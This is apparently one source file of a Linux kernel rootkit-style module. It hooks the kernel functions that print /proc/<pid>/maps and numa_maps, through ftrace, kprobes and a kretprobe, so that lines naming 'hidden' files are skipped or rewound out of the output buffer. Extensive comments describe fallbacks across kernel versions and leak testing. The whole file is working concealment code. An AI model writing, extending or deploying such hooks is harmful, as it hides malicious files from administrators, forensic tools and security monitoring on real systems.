#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"
#include "../include/hiding_maps.h"

static void (*orig_show_map_vma)(struct seq_file *m, struct vm_area_struct *vma);

/* v8.12 pre-audit: /proc/<pid>/numa_maps prints the file path directly
 * (fs/proc/task_mmu.c show_numa_map -> seq_path) and never goes through
 * show_map_vma, so the maps hook left this reader leaking hidden paths
 * for any mmap'ed hidden file. Same skip-the-line pattern. */
static int (*orig_show_numa_map)(struct seq_file *m, void *v);

static notrace int hooked_show_numa_map(struct seq_file *m, void *v)
{
    struct vm_area_struct *vma = v;
    struct file *f;
    char *buf;

    if (likely(vma)) {
        f = vma->vm_file;
        if (f && f->f_path.dentry) {
            buf = __getname();
            if (buf) {
                char *p = d_path(&f->f_path, buf, PATH_MAX);
                if (!IS_ERR(p) && should_hide_path_kern(p)) {
                    __putname(buf);
                    return 0; /* skip this mapping line entirely */
                }
                __putname(buf);
            }
        }
    }
    return orig_show_numa_map(m, v);
}

static notrace void hooked_show_map_vma(struct seq_file *m, struct vm_area_struct *vma)
{
    struct file *f;
    char *buf;

    if (likely(vma)) {
        f = vma->vm_file;
        if (f && f->f_path.dentry) {
            buf = __getname();
            if (buf) {
                char *p = d_path(&f->f_path, buf, PATH_MAX);
                if (!IS_ERR(p) && should_hide_path_kern(p)) {
                    __putname(buf);
                    return; /* skip this mapping line entirely */
                }
                __putname(buf);
            }
            /* buffer alloc failure: fail-open (print) — availability first */
        }
    }
    orig_show_map_vma(m, vma);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("show_map_vma", hooked_show_map_vma, &orig_show_map_vma),
    HOOK("show_numa_map", hooked_show_numa_map, &orig_show_numa_map),
};
#else
/* P6 phase 5: show_map_vma on the kprobe backend (<4.17). C-ABI args:
 * (struct seq_file *m = di, struct vm_area_struct *vma = si). The
 * ftrace body needs a PATH_MAX d_path buffer (__getname sleeps), which
 * is illegal in INT3 context — so the kprobe twin reads the path into
 * a per-CPU 512-byte buffer (pattern decision needs prefix+basename
 * only, same reasoning as nch_stat_pcpu_buf in hiding_stat.c). d_path
 * only reads kernel memory (no pagefault_disable needed); the per-CPU
 * buffer exists purely to avoid the sleeping __getname allocator in
 * the preempt-off INT3 context. Decision via
 * should_hide_path_kern on the truncated path; truncation → fail-open
 * (print). Hide → NCH_HIDE_ZERO: the retq/ax=0 gadget stops the real
 * show_map_vma before it prints the line, exactly what the ftrace
 * tier's early return does. show_numa_map stays ftrace-only (P6
 * backlog, no battery coverage). */
#define NCH_MAPS_PATH_BUF 512
static DEFINE_PER_CPU(char[NCH_MAPS_PATH_BUF], nch_maps_pcpu_buf);

static int hook_show_map_vma_kp(struct pt_regs *regs)
{
    struct vm_area_struct *vma = (struct vm_area_struct *)regs->si;
    struct file *f;
    char *buf;
    char *p;
    /* One-shot liveness probe: C13d still leaks on 4.4 with the kprobe
     * registered and nothing skipped. Print once on the first mapped
     * file seen: 'maps kprobe alive (path ...)' proves the probe fires
     * and the filter decision missed; silence means the site never
     * fires (inlined/unused symbol) despite resolving. */
    static bool nch_maps_alive_printed;
    static DEFINE_SPINLOCK(nch_maps_alive_lock);

    if (!vma)
        return 0;
    f = vma->vm_file;
    if (!f || !f->f_path.dentry)
        return 0;

    buf = this_cpu_ptr(nch_maps_pcpu_buf);
    p = d_path(&f->f_path, buf, NCH_MAPS_PATH_BUF);
    if (IS_ERR(p))
        return 0;               /* fail-open: let the line print */
    if (!READ_ONCE(nch_maps_alive_printed)) {
        unsigned long flags;

        spin_lock_irqsave(&nch_maps_alive_lock, flags);
        if (!nch_maps_alive_printed) {
            nch_maps_alive_printed = true;
            pr_err("nch: maps kprobe alive (path %s)\n", p);
        }
        spin_unlock_irqrestore(&nch_maps_alive_lock, flags);
    }
    return should_hide_path_kern(p) ? NCH_HIDE_ZERO : 0;
}

/* Fallback site for kernels where show_map_vma is inlined into its
 * single remaining caller (Ubuntu 4.4: the kallsyms symbol resolves but
 * the kprobe never fires — matrix 7a0c2b2 cell 10 printed no 'maps
 * kprobe alive' line while C13d leaked). show_map is the seq .show
 * callback: its address is taken by seq_operations, so it cannot be
 * inlined; args are the same (m=di, vma=si). When BOTH sites fire the
 * show_map_vma suppress already stopped the line, so the second
 * decision is a harmless no-op. */
static int hook_show_map_kp(struct pt_regs *regs)
{
    struct vm_area_struct *vma = (struct vm_area_struct *)regs->si;
    struct file *f;
    char *buf;
    char *p;

    if (!vma)
        return 0;
    f = vma->vm_file;
    if (!f || !f->f_path.dentry)
        return 0;
    buf = this_cpu_ptr(nch_maps_pcpu_buf);
    p = d_path(&f->f_path, buf, NCH_MAPS_PATH_BUF);
    if (IS_ERR(p))
        return 0;               /* fail-open: let the line print */
    return should_hide_path_kern(p) ? NCH_HIDE_ZERO : 0;
}

/* Tail-scan suppression for the <4.17 seq_file_path kretprobe below:
 * the maps line just written ends at m->count (no trailing newline
 * yet); find a hidden path fragment in that last line and rewind
 * m->count to the line start so the reader never sees it. */
static notrace void nch_maps_suppress_tail(struct seq_file *m)
{
    char *buf = m->buf;
    int end, start, i, hit = -1;
    char saved;

    if (!buf || m->count <= 0 || m->size <= 0 || m->count >= m->size)
        return;                 /* no spare byte for the pinned NUL: fail-open */
    end = m->count;
    start = end - 1;
    while (start >= 0 && buf[start] != '\n')
        start--;
    start++;                    /* first char of the current line */
    /* should_hide_path_kern strlen()s its argument, but the seq buffer
     * is NOT NUL-terminated at m->count — stale bytes from earlier
     * reads follow the live line, so an unbounded strlen matches or
     * misses on garbage. Pin a temporary NUL at the line end for the
     * duration of the match (restored before returning). */
    saved = buf[end];
    buf[end] = '\0';
    for (i = start; i < end; i++) {
        if (buf[i] == '/' && should_hide_path_kern(&buf[i])) {
            hit = start;
            break;
        }
    }
    buf[end] = saved;
    if (hit < 0)
        return;
    {
        static bool nch_maps_sup_printed;

        if (!READ_ONCE(nch_maps_sup_printed)) {
            WRITE_ONCE(nch_maps_sup_printed, true);
            pr_err("nch: maps tail suppress (count %d -> %d)\n",
                   end, hit > 0 ? hit - 1 : 0);
        }
    }
    /* Truncate the line: rewind count to the previous newline (or the
     * buffer start). The pending seq_putc('\n') then closes a blank
     * line, which every /proc/<pid>/maps parser skips. */
    m->count = hit > 0 ? hit - 1 : 0;
}

/* <4.17 suppression site for kernels where NEITHER show_map_vma nor
 * show_map resolves (Ubuntu 4.4: both kallsyms lookups returned -2 —
 * matrix 2533d64 cell 10 printed 'hook show_map_vma skipped (err -2)'
 * AND 'hook show_map skipped (err -2)' while C13d leaked).
 *
 * show_map_vma's file case renders the line as seq_printf(header) ->
 * seq_pad(m, ' ') -> seq_file_path(m, file, "\n") -> seq_putc('\n')
 * (verified in the v4.4.302 tree): the path bytes are committed INSIDE
 * seq_path, so a probe on seq_pad fires before the path exists in the
 * buffer at all (run 50570329720: probe tail ended 'fd:01 24430 ' with
 * no path while C13d leaked). seq_file_path is EXPORT_SYMBOL'd
 * (fs/seq_file.c — it cannot be inlined across TUs) and is exactly the
 * call that commits the path bytes, so a kretprobe on it fires with the
 * full line — header + pad + path — already in the buffer. */
struct nch_sfp_data {
    struct seq_file *m;
};

static notrace int nch_sfp_entry(struct kretprobe_instance *ri,
                                 struct pt_regs *regs)
{
    struct nch_sfp_data *d = (struct nch_sfp_data *)ri->data;

    d->m = (struct seq_file *)regs->di;
    return 0;
}

static notrace int nch_sfp_ret(struct kretprobe_instance *ri,
                               struct pt_regs *regs)
{
    struct nch_sfp_data *d = (struct nch_sfp_data *)ri->data;
    struct seq_file *m = d->m;
    const char *name;
    /* One-shot liveness probe: prove the kret fires on a maps reader
     * and show the buffer tail it sees (diagnosis twin of the retired
     * seq_pad probe). */
    static bool nch_sfp_alive_printed;

    if (!m || !m->file || !m->file->f_path.dentry)
        return 0;
    name = m->file->f_path.dentry->d_name.name;
    if (name && !READ_ONCE(nch_sfp_alive_printed) &&
        strcmp(name, "maps") == 0) {
        WRITE_ONCE(nch_sfp_alive_printed, true);
        pr_err("nch: sfp alive (name %s count %d tail %.60s)\n",
               name, m->count,
               (m->buf && m->count > 0) ?
                       m->buf + max_t(int, 0, m->count - 60) : "");
    }
    if (!name || strcmp(name, "maps") != 0)
        return 0;
    nch_maps_suppress_tail(m);
    return 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("show_map_vma", hook_show_map_vma_kp, NULL),
    HOOK("show_map", hook_show_map_kp, NULL),
    /* seq_file_path does not exist before 3.11 (3.10 show_map_vma
     * calls seq_path directly) — the row skips -ENOENT there, which is
     * fine: 3.10 resolves show_map_vma and suppresses at the source. */
    KHOOK_KRET("seq_file_path", nch_sfp_entry, nch_sfp_ret,
               sizeof(struct nch_sfp_data)),
};
#endif

notrace int hiding_maps_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_maps_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
